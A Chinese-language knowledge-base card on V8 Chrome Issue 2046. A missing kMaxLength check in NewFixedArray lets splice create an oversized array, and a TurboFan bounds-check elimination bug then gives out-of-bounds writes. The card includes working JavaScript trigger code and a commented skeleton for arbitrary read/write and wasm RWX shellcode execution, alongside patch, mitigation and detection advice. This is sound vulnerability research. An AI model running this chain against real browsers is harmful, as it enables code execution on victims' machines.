---
id: binary-pwn-browser-v8-issue-2046-newfixedarray-length-overflow-splice-turbofan-oob-wasm-rce
title: V8 Issue 2046：NewFixedArray/FixedDoubleArray 未校验 length，splice 造出超 kMaxLength 数组使 TurboFan 范围推断失真，MaybeGrowFastElements 消除 CheckBounds 后 OOB 写升级为 ArrayBuffer/wasm 任意读写 RCE
type: scenario
domain: binary
path: binary/pwn/browser
technique: v8-codestubassembler-newfixedarray-length-overflow-splice-reduce-maybegrowfastelements-replacewithvalue-oob-wasm-rwx-shellcode
tags:
- v8
- chrome
- browser
- turbofan
- type-confusion
- oob
- pointer-compression
- wasm
- shellcode
- pwn
cve: []
severity: high
confidence: high
affected_versions: V8 commit 64cadfcf4a56c0b3b9d3b5cc00905483850d6559
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V985
  verified_at: '2026-11-21T01:16:41+08:00'
  notes: 已对照原文核对：NewFixedArray/NewFixedDoubleArray 无 kMaxLength 校验（0x7fffffd/0x3fffffe）、splice 调用链 ArrayPrototypeSplice→FastArraySplice→FastSplice→Extract→ExtractFixedArray→NewFixedArray、PoC1/PoC2 规模与 0x3fffffc→0x3ffffff 计算、trigger 中 typer 区间(0,67108862)与实际 67108863→x=7、ReduceMaybeGrowFastElements/ReplaceWithValue effect 缺陷致新 CheckBounds 失 use、OOB 覆盖 length+elements、0x12333 backing_store、0xdead*2 找 wasm、wasmfunc-1+0x68 RWX、shellcode 均与原文一致；截图04 TFTyper 137 区间、截图08 CheckBounds 节点图、截图09 d8 运行输出与计算器均核对。卡片原写 shellcode 执行 /bin/sh 与 d8 x64.debug 有误，已按截图09修正为拉起 xcalc 且为 out/x64.release 环境。原文以 Chrome Issue 2046 标识、未给 CVE，cve 留空；affected_versions 归一为原文复现 commit。dedup 与既有 V8 JSCall/CreateObject/LoadElimination/OOB length 卡根因不同，判 new。未在真实浏览器目标复测。
url: /docs/binary/pwn/browser/binary-pwn-browser-v8-issue-2046-newfixedarray-length-overflow-splice-turbofan-oob-wasm-rce/
draft: false
kb_aliases:
- Chrome Issue 2046
- V8 NewFixedArray 长度未验证
- Array.prototype.splice 超长数组
- MaybeGrowFastElements 优化缺陷
- ReplaceWithValue 丢失 CheckBounds
- V8 OOB 转 wasm RCE
---

## 一句话结论

V8 的 `CodeStubAssembler::AllocateFixedArray` 中 `NewFixedArray`/`NewFixedDoubleArray` 宏在创建对象前没有校验 `length` 是否超过 `FixedArray::kMaxLength`（0x7fffffd）/`FixedDoubleArray::kMaxLength`（0x3fffffe）；`Array.prototype.splice` 的快速路径（FastArraySplice→FastSplice→Extract→ExtractFixedArray→NewFixedArray）没有长度检查，先用 `Array.prototype.concat.apply` 拼出刚好低于上限的巨型 double 数组（concat 快速路径的长度检查因此通过），再 `splice` 追加 3 个元素即可得到长度 `kMaxLength+1`（0x3ffffff）的 `FixedDoubleArray`。这个“超过编译器认知”的 length 让 TurboFan 对数组长度/索引的范围推断失真（实际 x=7 而编译器认为 (0,1)），`ReduceMaybeGrowFastElements` 又因 `ReplaceWithValue` 的 effect 处理缺陷让新建的 `CheckBounds` 节点失去 use 被删除，最终 `corrupting_array[x]=length_as_double` 越界写覆盖相邻数组的 length/elements，得到稳定 OOB 读写，再经 ArrayBuffer backing_store 任意读写与 wasm Instance +0x68 的 RWX 区写入 shellcode 完成 RCE。

## 原理

- **NewFixedArray 缺少长度校验**：两个宏只在 `length==0` 时返回 empty，否则直接 `new FixedArray/FixedDoubleArray{length: Convert<Smi>(length), ...}`，没有与 `kMaxLength` 比较；因此调用方只要传入超限长度就能创建超出设计上限的对象，破坏 V8 对数组长度的全局不变量。
- **splice 触发路径**：`ArrayPrototypeSplice → FastArraySplice → FastSplice → Extract → ExtractFixedArray → NewFixedArray`。splice 追加元素时新数组长度没有检查；而 `Array.prototype.concat` 的**快速路径**有 `FixedArray/FixedDoubleArray::kMaxLength < result_len → RangeError` 的检查，所以要先让 concat 走慢路径（给数组加自定义属性 `array.prop=1`），慢路径不查上限，从而拼出接近上限的数组，再由 splice 越过上限。
- **构造超限数组（PoC2，HOLEY_DOUBLE 更快）**：`array=Array(0x40000).fill(1.1)`；`args=Array(0xff).fill(array)` 得 0x3fc0000 个元素；`args.push(Array(0x40000-4).fill(2.2))` 后共 0x3fffffc；`Array.prototype.concat.apply([], args)` 把它压平（长度 < FixedDoubleArray::kMaxLength=0x3fffffe-1？原文注释：0x3fffffc = kMaxLength-2）；`giant_array.splice(giant_array.length, 0, 3.3, 3.3, 3.3)` 后长度为 0x3ffffff = kMaxLength+1。PoC1 用 SMI 数组与 0x80000 规模得到 `FixedArray::kMaxLength+3`。
- **TurboFan 范围推断失真**：typer 对 double 数组的 length 上限按 `kMaxLength` 推断（`Range(0, 67108862)`），实际 length 为 67108863。在 `trigger()` 中 `x=array.length; x-=67108861; x=Math.max(x,0); x*=6; x-=5; x=Math.max(x,0);`：按 typer 的区间算出 x∈(0,1)，而实际 x=7。
- **ReduceMaybeGrowFastElements + ReplaceWithValue 缺陷**：该优化在 `index_type.Max() < length_type.Min()` 时认为无需扩容，构造新的 `CheckBounds`（node_x，带 `kAbortOnOutOfBounds`）并 `ReplaceWithValue(node, elements)`。由于调用时 effect 参数为空，`ReplaceWithValue` 取原 MaybeGrowFastElements 的 effect 输入（旧的 CheckBounds node_y：index < length+1024）替换所有 effect use，node_x 没有任何 use 成为死节点。于是真正留下的边界检查只有 node_y；`x=7 < 2+1024` 通过，而 MaybeGrowFastElements 被消除，不会把数组转成 dictionary，越界 store 得以执行。
- **OOB 写与对象布局**：`corrupting_array[x] = length_as_double` 写到相邻 `corrupted_array` 对象上。指针压缩下 length 与 elements 各占 4 字节，8 字节 double 写入同时覆盖二者：最终 exp 用 `0x2424242400000001`，低 4 字节写 elements=1（使 OOB 数组从地址 0 开始索引）、高 4 字节把 length 写成极大值，得到可大范围越界读写的浮点数组。
- **从 OOB 到任意读写**：在 OOB 数组中按环境硬编码的 `search_space` 区间搜索 `ArrayBuffer(0x12333)` 的长度标记 0x12333，定位其 backing_store 指针槽位；把 backing_store 改成任意地址，再用与该 ArrayBuffer 关联的 DataView 读写，即得任意地址读写。
- **从任意读写到 RCE**：在对象中放 `{mark:0xdead, obj:wasmInstance}`，在 OOB 数组里搜 `0xdead*2=0x1bd5a` 找到 wasm 对象/函数指针；wasm Instance 的 RWX 代码区位于 `wasmfunc_addr - 1 + 0x68`，读出 rwx 地址后把 shellcode 写入并调用 `wasm_function()` 执行命令（原文 shellcode 实际拉起 `/usr/bin/xcalc` 计算器，见截图 09）。由于指针压缩字段只有 4 字节、double 读写 8 字节，读写字段时需按高/低 4 字节分情况处理。
- **利用稳定性**：搜索区间硬编码且部分区域可能不可访问，exp 有一定概率崩溃；需要反复运行/调整堆布局。

## 触发条件

- 目标为存在该缺陷的 V8 版本（原文复现 commit `64cadfcf4a56c0b3b9d3b5cc00905483850d6559`），d8 或 Chrome 渲染器均可；启用 TurboFan JIT。
- 构建为指针压缩（pointer compression）+ 64 位环境；启用 WebAssembly（用于最终 RWX shellcode）。
- 攻击者能在目标上下文执行任意 JavaScript（网页/渲染进程），且能接受多次尝试/崩溃重试。
- 利用需要针对目标版本/构建的堆布局调整 `search_space` 与偏移（0x68、0x12333 等），跨版本不通用。
- `Array.prototype.concat.apply` 慢路径与 splice 快速路径可按原文组合（splice 路径无长度检查）。

## 利用步骤

1. 用 `Array(0x40000).fill(1.1)`、`Array(0xff).fill(array)`、`push(Array(0x40000-4).fill(2.2))` 构造总长 0x3fffffc 的嵌套数组，`Array.prototype.concat.apply([], args)` 压平。
2. `giant_array.splice(giant_array.length, 0, 3.3, 3.3, 3.3)` 使长度变为 0x3ffffff（超过 `FixedDoubleArray::kMaxLength`）。
3. 定义 `length_as_double = f64(0x2424242400000001)` 与 `trigger(array)`（长度算术 + 两个数组 + 越界写），循环调用约 30000 次让 TurboFan 优化并触发类型混淆；取返回的 `corrupted_array` 作为 OOB 数组。
4. 用 `f2i/i2f`（Float64Array/BigUint64Array 共享缓冲区）做 double↔uint64 转换；按 `search_space` 搜索 0x12333 定位 ArrayBuffer 的 backing_store 槽位，改写为任意地址，配合 DataView 实现任意读写。
5. 在 OOB 数组搜索 `0x1bd5a`（0xdead*2）定位 wasm Instance/函数指针，计算 `wasmfunc_addr - 1 + 0x68` 得到 RWX 区。
6. 把 shellcode 写入 RWX 区并调用 `wasm_function()`，执行命令（原文为拉起 xcalc 计算器，截图 09）。
7. 在本地 d8（x64.debug/或 release）验证，配合 Turbolizer（`./d8 --trace-turbo poc.js`）观察 TFTyper 区间与 LoadElimination 阶段节点替换；授权测试后清理。

## PoC

核心触发（PoC2 简化）：

```javascript
array = Array(0x40000).fill(1.1);
args = Array(0x100 - 1).fill(array);
args.push(Array(0x40000 - 4).fill(2.2));
giant_array = Array.prototype.concat.apply([], args); // 0x3fffffc
giant_array.splice(giant_array.length, 0, 3.3, 3.3, 3.3); // 0x3ffffff = kMaxLength+1

length_as_double = new Float64Array(new BigUint64Array([0x2424242400000001n]).buffer)[0];

function trigger(array) {
  var x = array.length;      // typer: (0, 67108862), actual: 67108863
  x -= 67108861;             // typer: (-67108861, 1)
  x = Math.max(x, 0);        // typer: (0, 1)
  x *= 6;                    // typer: (0, 6)
  x -= 5;                    // typer: (-5, 1)
  x = Math.max(x, 0);        // typer: (0, 1), actual x = 7

  let corrupting_array = [0.1, 0.1];
  let corrupted_array = [0.1];
  corrupting_array[x] = length_as_double;  // OOB 写覆盖 corrupted_array 的 length/elements
  return [corrupting_array, corrupted_array];
}

for (let i = 0; i < 30000; ++i) trigger(giant_array);
var oob_array = trigger(giant_array)[1];
```

任意读写与 wasm 执行骨架（完整 exp 见原文；`search_space`/偏移按环境调）：

```javascript
var arraybuf = new ArrayBuffer(0x12333);
// f2i/i2f：Float64Array 与 BigUint64Array 共享 buffer 做 double<->uint64
// 在 oob_array 中搜索 0x12333 定位 ArrayBuffer 的 backing_store 槽位：
//   oob_array[idx] = i2f(target_addr); 再通过 DataView(arraybuf) 读写 target_addr
// 搜索 0x1bd5a（obj.mark=0xdead）定位 wasmInstance，rwx = wasmfunc_addr - 1 + 0x68
// dataview_write(wasm_rwx_addr, shellcode); wasm_function();
```

说明：原文在 d8 环境复现并成功执行 shellcode（截图 09 为 `out/x64.release` 下运行，输出泄露 wasm_func/wasm_rwx 地址后拉起计算器）；未在真实浏览器目标执行。

## 变体与关联

- **同类 V8 类型混淆/OOB 卡**：`[[binary-pwn-browser-v8-cve-2020-6418-jscall-pop-side-effect-type-confusion-wasm-rce]]`、`[[binary-pwn-browser-v8-cve-2018-17463-object-create-side-effect-checkmaps-type-confusion]]`、`[[binary-pwn-browser-v8-load-elimination-transition-elements-killmaps-type-confusion]]`、`[[binary-pwn-browser-v8-escape-analysis-virtual-object-map-cache-type-confusion]]`；本卡特有的是“NewFixedArray 长度不变量破坏 → typer 区间失真 → ReduceMaybeGrowFastElements/ReplaceWithValue 缺陷”。
- **OOB 写转化技巧**：`[[binary-pwn-browser-v8-oob-length-overwrite-bypass-elements-map-check-addrof-fakeobj]]`（只改 length 不改 elements，规避新版 map 校验）；本卡直接 8 字节同时覆盖 length+elements（elements=1 从 0 开始搜索），需处理指针压缩高低 4 字节。
- **wasm RWX 收尾**：多张 V8 卡都用 wasm Instance 的 RWX 区写 shellcode，见 `[[binary-pwn-browser-v8-wasm-frame-state-type-confusion]]`、`[[binary-pwn-browser-d8-serializer-wasm-module-code-patch-shellcode]]`；新版 Chrome 的 wasm 写保护/沙箱会削弱此路径，需要进一步沙箱逃逸。
- **缓解演进**：后续 V8 给 FixedArray 分配加长度检查、修复 ReplaceWithValue 的 effect 处理；`--no-wasm`/wasm W^X、指针压缩与 V8 沙箱会改变该 exp 的可利用性。

## 检测与防御

- **修复**：升级到包含该 Issue 修复的 Chrome/V8（`AllocateFixedArray` 增加 `length > kMaxLength` 检查、修正 `ReduceMaybeGrowFastElements`/`ReplaceWithValue`）；跟踪 V8 安全补丁。
- **缓解**：Chrome 渲染器沙箱、站点隔离；禁用不必要的 JIT/wasm（企业策略）；开启 V8 沙箱与 wasm 写保护；及时更新浏览器与内嵌 Chromium 组件。
- **检测**：页面 JS 出现超大数组分配（几十万元素嵌套 `Array.fill`）、`Array.prototype.concat.apply` 压平、对超长数组的 `splice(length,0,...)`、`Math.max` 链式范围算术、频繁 GC/崩溃重试；渲染进程异常崩溃与大内存分配告警。
- **研究侧**：用 `--trace-turbo` + Turbolizer 检查 typer 区间与实际值不一致、CheckBounds 节点被消除；对新版本回归该 PoC 验证缓解。
